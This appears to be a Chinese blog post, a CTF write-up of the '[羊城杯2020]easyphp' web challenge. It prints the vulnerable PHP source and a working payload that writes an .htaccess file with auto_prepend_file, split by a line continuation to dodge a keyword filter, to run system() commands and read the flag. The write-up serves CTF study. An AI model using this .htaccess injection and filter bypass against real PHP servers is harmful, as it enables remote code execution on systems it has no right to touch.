---
title: "[羊城杯2020]easyphp"
category: "笔记"
date: "2024-07-16T09:05:00+08:00"
slug: "yangchengbei2020-easyphp"
excerpt: ".htaccess的利用，rce，绕过"
tags: ["CTF","Web"]
series: "CTF 刷题记录"
seriesOrder: 20
image: "/assets/template/cover-piano.webp"
cardPosition: "50% 50%"
---

## .htaccess的利用，rce，绕过

```php
 <?php
    $files = scandir('./');
    foreach($files as $file) {
        if(is_file($file)){
            if ($file !== "index.php") {
                unlink($file);
            }
        }
    }
    if(!isset($_GET['content']) || !isset($_GET['filename'])) {
        highlight_file(__FILE__);
        die();
    }
    $content = $_GET['content'];
    if(stristr($content,'on') || stristr($content,'html') || stristr($content,'type') || stristr($content,'flag') || stristr($content,'upload') || stristr($content,'file')) {
        echo "Hacker";
        die();
    }
    $filename = $_GET['filename'];
    if(preg_match("/[^a-z\.]/", $filename) == 1) {
        echo "Hacker";
        die();
    }
    $files = scandir('./');
    foreach($files as $file) {
        if(is_file($file)){
            if ($file !== "index.php") {
                unlink($file);
            }
        }
    }
    file_put_contents($filename, $content . "\nHello, world");
?>
```

上来直接给代码了
可以看到代码不长，主要利用的就是最下面的file\_put\_contents这个函数，要写入文件，同时还判断原先的目录下是不是只有index.php文件，删除其他的
那么我们可以先尝试对index.php进行变量覆盖,测试之后发现行不通，也就是说他不能执行代码，只是当字符串写入了，因为复现环境太难搞了就不放图了
之后，我搜到了一篇文章学了很多https://blog.csdn.net/solitudi/article/details/116666720

![](/assets/legacy/6e70a800dcd4.webp)

可以看到这里有个htaccess文件，也就是说我们可以用配置文件去将自己改成可执行文件从而执行
那么按照他的payload上，记得要将回车和＃进行url编码不然会出问题的
payload

```php
php_value auto_prepend_fi\
le .htaccess
#<?php system("ls")?>\

?content=php_value auto_prepend_fi\%0ale .htaccess%0a%23<?php system("ls")?>\&filename=.htaccess

?content=php_value auto_prepend_fi\%0ale .htaccess%0a%23<?php system("ls /")?>\&filename=.htaccess

?content=php_value auto_prepend_fi\%0ale .htaccess%0a%23<?php system("cat /fl'a'g")?>\&filename=.htaccess
```

![](/assets/legacy/62288ef033f5.webp)

拿到flag

### 总结

这个题目让我知道了htaccess的其他用法，不只限于文件上传，要灵活运用
